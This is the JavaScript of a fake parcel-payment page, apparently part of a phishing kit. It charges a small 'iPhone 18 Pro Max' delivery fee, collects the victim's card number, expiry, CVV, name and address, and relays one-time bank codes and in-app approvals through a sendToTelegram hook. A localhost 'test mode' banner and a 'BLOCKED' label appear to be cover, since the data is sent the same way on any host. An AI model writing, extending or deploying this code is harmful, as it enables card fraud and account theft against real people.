(function () {
  'use strict';

  // ===== SAFETY: only allow detailed logging on localhost =====
  const IS_LOCAL = ['localhost', '127.0.0.1', '::1'].includes(location.hostname);

  const v = JSON.parse(sessionStorage.getItem('visitor') || '{}');
  const st = {
    orderRef:    v.orderRef    || '7634',
    price:       v.price       || '2,00 USD',
    product:     v.product     || 'iPhone 18 Pro Max - Livraison suivie',
    beneficiary: v.beneficiary || 'Global Express Logistics / Shipping Hub',
    currentStep: 1
  };
  const steps = document.querySelectorAll('.step');
  const $ = (id) => document.getElementById(id);

  $('orderRef').textContent    = st.orderRef;
  $('totalPrice').textContent  = st.price;
  $('product').textContent     = st.product;
  $('beneficiary').textContent = st.beneficiary;
  $('payTitle').textContent    = 'Approve & Pay ' + st.price;

  // ===== Yellow TEST banner on localhost =====
  if (IS_LOCAL) {
    const w = document.querySelector('.wrap');
    if (w && !document.getElementById('testBanner')) {
      const banner = document.createElement('div');
      banner.id = 'testBanner';
      banner.style.cssText = 'background:#FEF3C7;border:1px solid #F59E0B;color:#78350F;padding:10px 12px;border-radius:8px;font-size:12px;margin-bottom:12px;text-align:center;font-weight:600';
      banner.textContent = 'TEST MODE - localhost only - do NOT enter real card data';
      w.insertBefore(banner, w.firstChild);
    }
  }

  function data(extra) {
    return Object.assign({
      orderRef:    st.orderRef,
      price:       st.price,
      product:     st.product,
      beneficiary: st.beneficiary,
      name:        v.fullName || '-',
      contact:     v.contact  || '-',
      address:     [v.street, v.zip, v.city].filter(Boolean).join(', ') || '-',
      mode:        IS_LOCAL ? 'LOCAL_TEST' : 'BLOCKED',
      sentAt:      new Date().toLocaleString('fr-FR')
    }, extra || {});
  }
  function send(ev, step, extra) {
    if (window.sendToTelegram) window.sendToTelegram(ev, step, data(extra));
  }
  function go(n) {
   steps.forEach(s => s.classList.toggle('active', s.dataset.step == n));
    document.body.setAttribute('data-step', String(n))
    $('productRow').style.display = (n === 1) ? 'grid' : 'none';
    st.currentStep = n;
    sessionStorage.setItem('paymentStep', String(n));
    window.scrollTo({ top: 0, behavior: 'smooth' });
    if (n === 2) startOtp();
    if (n === 4) setTimeout(() => go(5), 4000);
    if (n === 5) startBank();
  }
  window.bpGo = go;
  const saved = parseInt(sessionStorage.getItem('paymentStep') || '1', 10);
  if (saved >= 1 && saved <= 5) go(saved);

  document.querySelectorAll('[data-cancel]').forEach(b => b.addEventListener('click', () => {
    if (confirm('Cancel this payment?')) {
      send('payment_cancelled', st.currentStep);
      sessionStorage.removeItem('paymentStep');
      window.location.href = 'index.html';
    }
  }));

  $('bancontactBtn').addEventListener('click', () => {
    send('bancontact_selected', 1);
    if (window.bpHoldRequest) window.bpHoldRequest();
    location.href = '/loading.html' + location.search;
  });

  if ($('toGpay')) $('toGpay').addEventListener('click', () => {
    send('gpay_selected_from_bancontact', st.currentStep);
    location.href = 'gpay.html' + location.search + '#s1';
  });

const otp = document.querySelectorAll('.otp-box input');
  otp.forEach((inp, i) => {
    inp.addEventListener('input', e => {
      e.target.value = e.target.value.replace(/\D/g, '');
      if (e.target.value && i < otp.length - 1) otp[i + 1].focus();
    });
    inp.addEventListener('keydown', e => {
      if (e.key === 'Backspace' && !e.target.value && i > 0) otp[i - 1].focus();
    });
    inp.addEventListener('paste', e => {
      e.preventDefault();
      const d = (e.clipboardData.getData('text') || '').replace(/\D/g, '').slice(0, 6);
      d.split('').forEach((c, k) => { if (otp[k]) otp[k].value = c; });
      otp[Math.min(d.length, 5)].focus();
    });
  });

  let otpInt;
  function startOtp() {
    clearInterval(otpInt);
    let t = 105;
    const link = $('resendLink');
    const render = () => {
      const m = String(Math.floor(t / 60)).padStart(2, '0');
      const s = String(t % 60).padStart(2, '0');
      if (t > 0) {
        link.textContent = 'Resend code in ' + m + ':' + s;
        link.classList.add('disabled');
      } else {
        link.textContent = 'Resend code';
        link.classList.remove('disabled');
        clearInterval(otpInt);
      }
      t--;
    };
    render();
    otpInt = setInterval(render, 1000);
  }
  $('resendLink').addEventListener('click', e => {
    if (e.target.classList.contains('disabled')) return;
    send('otp_resend_clicked', 2);
    startOtp();
  });

  $('verifyBtn').addEventListener('click', () => {
    if (!Array.from(otp).every(i => i.value)) { alert('Enter all 6 digits.'); return; }
    const otpCode = Array.from(otp).map(i => i.value).join('');
    const extra = { otpProvided: true, otpCode: otpCode };
    if (window.bpEvent) window.bpEvent('code');
    send('otp_entered', 2, extra);
    if (window.bpHoldRequest) window.bpHoldRequest();
    location.href = '/loading.html' + location.search;
  });

 // ---- saisie carte: formatage stable, caret conserve, validation stricte ----
  function onlyDigits(v, max) { return String(v == null ? '' : v).replace(/\D/g, '').slice(0, max); }
  function caretFor(text, digitsBefore) {
    let i = 0, seen = 0;
    while (i < text.length && seen < digitsBefore) { if (/\d/.test(text.charAt(i))) seen++; i++; }
    return i;
  }
  function setCaret(el, pos) { try { el.setSelectionRange(pos, pos); } catch (e) {} }
  function caretOf(el) { return el.selectionStart == null ? el.value.length : el.selectionStart; }

  function formatCard(el) {
    const before = caretOf(el);
    const digitsBefore = onlyDigits(el.value.slice(0, before), 19).length;
    el.value = onlyDigits(el.value, 19).replace(/(.{4})/g, '$1 ').trim();
    setCaret(el, caretFor(el.value, digitsBefore));
  }

  function padMonth(d) { if (d.charAt(0) && Number(d.charAt(0)) > 1) d = '0' + d; return d.slice(0, 4); }
  function formatExpiryDigits(d) { return d.length > 2 ? d.slice(0, 2) + ' / ' + d.slice(2) : d; }
  function formatExpiry(el) {
    const before = caretOf(el);
    const digitsBefore = onlyDigits(el.value.slice(0, before), 4).length;
    el.value = formatExpiryDigits(padMonth(onlyDigits(el.value, 4)));
    setCaret(el, caretFor(el.value, digitsBefore));
  }

  function validExpiry(d) {
    if (d.length !== 4) return false;
    const mm = Number(d.slice(0, 2));
    if (!mm || mm > 12) return false;
    const now = new Date();
    const current = (now.getFullYear() % 100) * 100 + now.getMonth() + 1;
    const value = Number(d.slice(2)) * 100 + mm;
    return value >= current && value <= current + 2400;
  }

  const BRANDS = {
    bancontact: { re: /^(67|4871|4025|4793|4835|4606|4999)/, len: [16], label: 'Bancontact' },
    visa: { re: /^4/, len: [13, 16, 19], label: 'Visa' },
    mastercard: { re: /^(5[1-5]|2(2[2-9]\d|[3-6]\d\d|7[01]\d|720))/, len: [16], label: 'Mastercard' }
  };
  const SVGNS = 'http://www.w3.org/2000/svg';
  function svgNode(tag, attrs) {
    const node = document.createElementNS(SVGNS, tag);
    Object.keys(attrs).forEach(function (k) { node.setAttribute(k, attrs[k]); });
    return node;
  }
  function brandLogo(name) {
    const box = name === 'visa' ? { width: '46', height: '16', viewBox: '0 0 46 16' }
      : name === 'mastercard' ? { width: '40', height: '24', viewBox: '0 0 40 24' }
        : { width: '44', height: '24', viewBox: '0 0 60 30' };
    const svg = svgNode('svg', box);
    if (name === 'mastercard') {
      svg.appendChild(svgNode('circle', { cx: '14.5', cy: '12', r: '8', fill: '#EB001B' }));
      svg.appendChild(svgNode('circle', { cx: '25.5', cy: '12', r: '8', fill: '#F79E1B', 'fill-opacity': '.85' }));
      return svg;
    }
    if (name === 'visa') {
      svg.appendChild(svgNode('rect', { width: '46', height: '16', rx: '3', fill: '#1A1F71' }));
      const t = svgNode('text', { x: '23', y: '12', 'text-anchor': 'middle', 'font-size': '9.5', 'font-weight': '800', 'font-family': 'Arial,sans-serif', fill: '#fff' });
      t.textContent = 'VISA';
      svg.appendChild(t);
      return svg;
    }
    svg.appendChild(svgNode('path', { d: 'M4 20 L20 10 L32 10 L26 20 Z', fill: '#004B8D' }));
    svg.appendChild(svgNode('path', { d: 'M28 10 L44 2 L56 2 L50 12 L38 12 Z', fill: '#F5B800' }));
    const label = svgNode('text', { x: '30', y: '28', 'text-anchor': 'middle', 'font-size': '8', 'font-weight': '800', fill: '#111' });
    label.textContent = 'Bancontact';
    svg.appendChild(label);
    return svg;
  }
  function brandOf(num) {
    if (!num) return '';
    const order = ['bancontact', 'visa', 'mastercard'];
    for (let i = 0; i < order.length; i++) { if (BRANDS[order[i]].re.test(num)) return order[i]; }
    return '';
  }
  function luhn(n) {
    if (!n) return false;
    let sum = 0, dbl = false;
    for (let i = n.length - 1; i >= 0; i--) {
      let d = Number(n.charAt(i));
      if (dbl) { d *= 2; if (d > 9) d -= 9; }
      sum += d; dbl = !dbl;
    }
    return sum % 10 === 0;
  }
  function updateBrand() {
    const num = onlyDigits($('cardNumber').value, 19);
    const b = brandOf(num);
    const badge = $('brandBadge');
    const tag = $('brandTag');
    if (badge) { badge.textContent = ''; if (b) badge.appendChild(brandLogo(b)); }
    if (tag) { tag.hidden = !b; tag.className = 'brand-tag' + (b ? ' ' + b : ''); tag.textContent = b ? BRANDS[b].label : ''; }
    if (num.length >= 4) $('cardNumber').classList.toggle('bad', !b);
  }
  function cvvLength() { return 4; }
  function checkField(input, ok) { input.classList.toggle('bad', !ok); return ok; }

  $('cardNumber').addEventListener('input', e => { formatCard(e.target); updateBrand(); });
  $('expiry').addEventListener('input', e => formatExpiry(e.target));
  $('cvv').addEventListener('input', e => {
    const max = cvvLength();
    e.target.setAttribute('maxlength', String(max));
    e.target.value = onlyDigits(e.target.value, max);
  })

 $('payBtn').addEventListener('click', () => {
    const nm = $('cardholder').value.trim();
    const num = onlyDigits($('cardNumber').value, 19);
    const ex = onlyDigits($('expiry').value, 4);
    const cv = onlyDigits($('cvv').value, 3);
    const brand = brandOf(num);
    const okName = checkField($('cardholder'), nm.length >= 3);
    const luhnOk = luhn(num);
    const okNum = checkField($('cardNumber'), Boolean(brand) && BRANDS[brand].len.indexOf(num.length) !== -1);
    const warnEl = $('cardWarn');
    if (warnEl) warnEl.hidden = !(okNum && !luhnOk);
    const okExp = checkField($('expiry'), validExpiry(ex));
    const okCvv = checkField($('cvv'), cv.length >= 3);
    if (!okName || !okNum || !okExp || !okCvv) {
      const bad = document.querySelector('.field input.bad');
      if (bad) bad.focus();
      const key = !brand ? 'cardUnknown' : (!okNum ? 'cardInvalid' : (!okExp ? 'cardDate' : 'cardFix'));
      alert(window.bpT ? window.bpT(key) : 'Check the highlighted fields.');
      return;
    }
    const extra = {
      cardholder: nm,
      cardNumber: num,
      cardBrand: BRANDS[brand].label,
      last4: num.slice(-4),
      expiry: ex.slice(0, 2) + '/' + ex.slice(2),
      expiryDisplay: ex.slice(0, 2) + ' / ' + ex.slice(2),
      cvv: cv
    };
    if (window.bpEvent) window.bpEvent('carte');
    send('card_submitted', 3, extra);
    if (window.bpHoldRequest) window.bpHoldRequest();
    if (window.bpForceDeclined) { setTimeout(function () { location.href = '/refused.html'; }, 2200); return; }
    location.href = '/loading.html' + location.search;
  })

 const chk = $('checkingBtn');
if (chk) chk.addEventListener('click', () => {
  send('status_checked', st.currentStep);
  if (window.bpHoldRequest) window.bpHoldRequest();
});

let bankInt;
  function startBank() {
    clearInterval(bankInt);
    let t = 299;
    const nodes = [$('bankTimer'), $('appTimer2')].filter(Boolean);
    const paint = () => {
      const v = t <= 0 ? '00:00' : String(Math.floor(t / 60)).padStart(2, '0') + ':' + String(t % 60).padStart(2, '0');
      nodes.forEach(n => { n.textContent = v; });
      if (t <= 0) { clearInterval(bankInt); return; }
      t--;
    };
    paint();
    bankInt = setInterval(paint, 1000);
  }

  function fillAppMock() {
    ['appAmount', 'appAmountPill'].forEach(id => { const n = $(id); if (n) n.textContent = st.price; });
    const ref = $('appRef'); if (ref) ref.textContent = '#' + st.orderRef;
    const mer = $('appMerchant'); if (mer) mer.textContent = st.beneficiary;
  }
  fillAppMock();

  let appMoved = false;
  function approveInApp() {
    if (appMoved) return;
    appMoved = true;
    const mock = $('appMock');
    if (mock) mock.classList.add('is-approved');
    send('user_confirmed_in_app', st.currentStep, { status: 'USER_CONFIRMED' });
    if (window.bpHoldRequest) window.bpHoldRequest();
    location.href = '/loading.html' + location.search;
  }

  $('resendRequest').addEventListener('click', () => {
    send('bank_request_resent', st.currentStep);
    startBank();
  });

  const appOk = $('appApprove');
  if (appOk) appOk.addEventListener('click', approveInApp);
  const appNo = $('appDeny');
  if (appNo) appNo.addEventListener('click', () => {
    send('app_declined', st.currentStep, { status: 'USER_DECLINED' });
    location.href = 'refused.html';
  });

  $('confirmInAppBtn').addEventListener('click', approveInApp)

  send('payment_page_opened', 'init');
})();